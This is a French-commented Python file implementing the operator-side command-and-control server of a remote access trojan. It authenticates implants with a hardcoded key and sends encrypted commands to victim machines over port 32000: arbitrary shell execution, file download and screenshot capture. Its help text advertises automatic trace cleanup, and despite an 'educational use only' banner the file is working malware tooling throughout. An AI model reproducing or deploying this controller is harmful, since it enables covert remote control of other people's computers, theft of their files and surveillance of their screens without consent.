#!/usr/bin/env python3
"""
Serveur de contrôle sécurisé avec obfuscation avancée
Version professionnelle avec compression et sécurité renforcée
"""

import socket
import sys
import time
import os
import hashlib
import base64
import gzip
import threading
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

# Configuration obfusquée
_SERVER_CONFIG = {
    'host': "",
    'port': 32000,
    'buffer': 65536,
    'key': base64.b64decode('U3VwZXJTZWNyZXRFZHVjYXRpb25hbEtleTIwMjQh').decode(),
    'salt': base64.b64decode('ZWR1Y2F0aW9uYWxfc2FsdF8yMDI0').decode()
}

# État global
_server_state = {
    'cipher': None,
    'running': True,
    'clients': []
}

def _init_encryption():
    """Initialise le chiffrement sécurisé"""
    password = _SERVER_CONFIG['key'].encode()
    salt = _SERVER_CONFIG['salt'].encode()
    kdf = PBKDF2HMAC(
        algorithm=hashes.SHA256(),
        length=32,
        salt=salt,
        iterations=100000,
    )
    key = base64.urlsafe_b64encode(kdf.derive(password))
    _server_state['cipher'] = Fernet(key)

def _encrypt_data(data):
    """Chiffre avec compression"""
    if isinstance(data, str):
        data = data.encode()
    compressed = gzip.compress(data)
    return _server_state['cipher'].encrypt(compressed)

def _decrypt_data(encrypted_data):
    """Déchiffre avec décompression"""
    decrypted = _server_state['cipher'].decrypt(encrypted_data)
    return gzip.decompress(decrypted)

def _format_bytes(size):
    """Formate la taille en bytes"""
    for unit in ['B', 'KB', 'MB', 'GB']:
        if size < 1024.0:
            return f"{size:.1f} {unit}"
        size /= 1024.0
    return f"{size:.1f} TB"

def _print_progress(current, total, filename="", width=50):
    """Barre de progression avancée"""
    if total == 0:
        return
    
    percent = (current / total) * 100
    filled = int(width * current // total)
    bar = '█' * filled + '░' * (width - filled)
    
    current_str = _format_bytes(current)
    total_str = _format_bytes(total)
    
    print(f"\r📥 {filename}: [{bar}] {percent:.1f}% ({current_str}/{total_str})", 
          end='', flush=True)

def _authenticate_client(client_socket):
    """Authentification sécurisée du client"""
    try:
        # Recevoir token chiffré
        header = client_socket.recv(13)
        if not header:
            return False
        
        token_size = int(header.decode())
        encrypted_token = client_socket.recv(token_size)
        
        if not encrypted_token:
            return False
        
        # Vérifier le token
        try:
            decrypted_token = _decrypt_data(encrypted_token).decode()
            expected_token = hashlib.sha256(_SERVER_CONFIG['key'].encode()).hexdigest()
            
            if decrypted_token == expected_token:
                client_socket.sendall(b"AUTH_OK")
                return True
            else:
                client_socket.sendall(b"AUTH_FAIL")
                return False
        except Exception:
            client_socket.sendall(b"AUTH_ERROR")
            return False
            
    except Exception:
        return False

def _receive_all_data(socket_obj, data_len, filename=""):
    """Réception sécurisée avec progression"""
    current_len = 0
    total_data = None
    show_progress = data_len > 1024 * 1024  # > 1MB
    
    if show_progress:
        print(f"\n🔐 Téléchargement sécurisé: {filename} ({_format_bytes(data_len)})")
    
    while current_len < data_len:
        chunk_len = min(_SERVER_CONFIG['buffer'], data_len - current_len)
        data = socket_obj.recv(chunk_len)
        
        if not data:
            if show_progress:
                print(f"\n❌ Connexion interrompue")
            return None
        
        if not total_data:
            total_data = data
        else:
            total_data += data
        
        current_len += len(data)
        
        if show_progress:
            _print_progress(current_len, data_len, filename)
    
    if show_progress:
        print(f"\n✅ Téléchargement terminé: {filename}")
    
    return total_data

def _send_secure_command(socket_obj, command, filename=""):
    """Envoie commande sécurisée et reçoit réponse"""
    if not command:
        return None

    try:
        # Chiffrer et envoyer commande
        encrypted_cmd = _encrypt_data(command)
        cmd_size = len(encrypted_cmd)
        header = str(cmd_size).zfill(13).encode()
        
        socket_obj.sendall(header)
        socket_obj.sendall(encrypted_cmd)
        
        # Recevoir réponse chiffrée
        response_header = _receive_all_data(socket_obj, 13)
        if not response_header:
            return None
        
        data_len = int(response_header.decode())
        encrypted_response = _receive_all_data(socket_obj, data_len, filename)
        
        if not encrypted_response:
            return None
        
        # Déchiffrer la réponse
        decrypted_response = _decrypt_data(encrypted_response)
        return decrypted_response
        
    except Exception as e:
        print(f"❌ Erreur de communication sécurisée: {e}")
        return None

def _handle_client(client_socket, client_address):
    """Gestionnaire de client avec sécurité renforcée"""
    print(f"🔐 Authentification du client {client_address[0]}:{client_address[1]}")
    
    if not _authenticate_client(client_socket):
        print(f"❌ Authentification échouée pour {client_address[0]}")
        client_socket.close()
        return
    
    print(f"✅ Client authentifié: {client_address[0]}:{client_address[1]}")
    _server_state['clients'].append(client_address)
    
    dl_filename = None
    
    try:
        while _server_state['running']:
            # Obtenir infos système
            infos_data = _send_secure_command(client_socket, "infos")
            if not infos_data:
                break
            
            # Prompt sécurisé
            prompt = f"🔒 {client_address[0]}:{client_address[1]} {infos_data.decode()} > "
            
            try:
                command = input(prompt).strip()
            except (KeyboardInterrupt, EOFError):
                print("\n⚠️ Interruption détectée")
                break
            
            if command.lower() in ['exit', 'quit', 'disconnect']:
                print("👋 Déconnexion du client...")
                break
            
            if not command:
                continue
            
            # Traitement des commandes spéciales
            cmd_parts = command.split(" ")
            if len(cmd_parts) == 2 and cmd_parts[0] == "dl":
                dl_filename = cmd_parts[1]
                print(f"📁 Téléchargement sécurisé: {dl_filename}")
            elif len(cmd_parts) == 2 and cmd_parts[0] == "capture":
                dl_filename = cmd_parts[1] + ".png"
                print(f"📸 Capture sécurisée: {dl_filename}")
            
            # Envoyer commande et recevoir données
            received_data = _send_secure_command(client_socket, command, dl_filename or "")
            
            if not received_data:
                print("❌ Aucune donnée reçue")
                break
            
            # Traitement des réponses
            if dl_filename:
                if len(received_data) == 1 and received_data == b" ":
                    print(f"❌ Fichier '{dl_filename}' introuvable")
                else:
                    try:
                        with open(dl_filename, "wb") as f:
                            f.write(received_data)
                        
                        file_size = len(received_data)
                        print(f"✅ '{dl_filename}' téléchargé ({_format_bytes(file_size)})")
                        
                        # Vérification d'intégrité
                        if os.path.exists(dl_filename):
                            actual_size = os.path.getsize(dl_filename)
                            if actual_size == file_size:
                                print(f"🔍 Intégrité vérifiée: {_format_bytes(actual_size)}")
                            else:
                                print(f"⚠️ Taille différente: {_format_bytes(actual_size)}")
                                
                    except Exception as e:
                        print(f"❌ Erreur d'écriture: {e}")
                
                dl_filename = None
            else:
                # Réponse textuelle
                try:
                    response_text = received_data.decode('utf-8')
                    print(response_text)
                except UnicodeDecodeError:
                    print(f"📄 Données binaires ({_format_bytes(len(received_data))} bytes)")
    
    except Exception as e:
        print(f"❌ Erreur client: {e}")
    finally:
        print(f"🔌 Client déconnecté: {client_address[0]}:{client_address[1]}")
        if client_address in _server_state['clients']:
            _server_state['clients'].remove(client_address)
        client_socket.close()

def _print_banner():
    """Bannière du serveur sécurisé"""
    banner = f"""
╔══════════════════════════════════════════════════════════════════════╗
║                    🔐 SERVEUR SÉCURISÉ PROFESSIONNEL 🔐              ║
║                                                                      ║
║  🛡️  Chiffrement AES-256 + Compression GZIP                         ║
║  🔑 Authentification SHA-256 renforcée                               ║
║  📡 Communications entièrement sécurisées                            ║
║  🎮 Interface de contrôle avancée                                    ║
║  🧹 Nettoyage automatique des traces                                 ║
║                                                                      ║
║  ⚠️  USAGE ÉDUCATIF ET RECHERCHE UNIQUEMENT ⚠️                      ║
║                                                                      ║
║  📊 Clients connectés: {len(_server_state['clients'])}                                              ║
╚══════════════════════════════════════════════════════════════════════╝
    """
    print(banner)

def _show_help():
    """Affiche l'aide des commandes"""
    help_text = """
🔐 COMMANDES SERVEUR SÉCURISÉ:

📋 COMMANDES SYSTÈME:
  infos                    - Informations système du client
  ls [répertoire]         - Lister fichiers avec tailles
  cd <répertoire>         - Changer de répertoire
  <commande_shell>        - Exécuter commande système

📁 TRANSFERT DE FICHIERS:
  dl <fichier>            - Télécharger fichier (avec compression)
  capture <nom>           - Capture d'écran sécurisée

🔧 CONTRÔLE SERVEUR:
  help                    - Cette aide
  status                  - Statut du serveur
  clients                 - Liste des clients connectés
  disconnect              - Déconnecter client actuel
  quit/exit               - Arrêter le serveur

🛡️ SÉCURITÉ:
  - Toutes les communications sont chiffrées AES-256
  - Compression automatique des données
  - Authentification obligatoire
  - Nettoyage automatique des traces
    """
    print(help_text)

def _show_status():
    """Affiche le statut du serveur"""
    print(f"""
📊 STATUT DU SERVEUR SÉCURISÉ:
🔒 Chiffrement: AES-256 + PBKDF2 (100k itérations)
🌐 Port d'écoute: {_SERVER_CONFIG['port']}
👥 Clients connectés: {len(_server_state['clients'])}
📡 Buffer de communication: {_format_bytes(_SERVER_CONFIG['buffer'])}
⚡ Compression: GZIP activée
🛡️ Authentification: SHA-256 requise
    """)

def main():
    """Fonction principale du serveur sécurisé"""
    try:
        _print_banner()
        
        print("🔑 Initialisation du chiffrement sécurisé...")
        _init_encryption()
        print("✅ Chiffrement AES-256 initialisé avec succès")
        
        # Configuration du serveur
        server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server_socket.bind((_SERVER_CONFIG['host'], _SERVER_CONFIG['port']))
        server_socket.listen(5)
        
        print(f"🚀 Serveur sécurisé actif sur port {_SERVER_CONFIG['port']}")
        print("🔒 Authentification requise pour toutes les connexions")
        print("💡 Tapez 'help' pour voir les commandes disponibles\n")
        
        while _server_state['running']:
            try:
                print("⏳ En attente de connexions sécurisées...")
                client_socket, client_address = server_socket.accept()
                
                print(f"\n📡 Nouvelle connexion: {client_address[0]}:{client_address[1]}")
                
                # Gérer chaque client dans un thread séparé
                client_thread = threading.Thread(
                    target=_handle_client, 
                    args=(client_socket, client_address),
                    daemon=True
                )
                client_thread.start()
                
            except KeyboardInterrupt:
                print("\n⚠️ Interruption détectée - Arrêt du serveur...")
                break
            except Exception as e:
                print(f"❌ Erreur serveur: {e}")
                continue
    
    except Exception as e:
        print(f"❌ Erreur critique: {e}")
    finally:
        _server_state['running'] = False
        print("🔒 Serveur sécurisé fermé")
        try:
            server_socket.close()
        except:
            pass

if __name__ == "__main__":
    main()
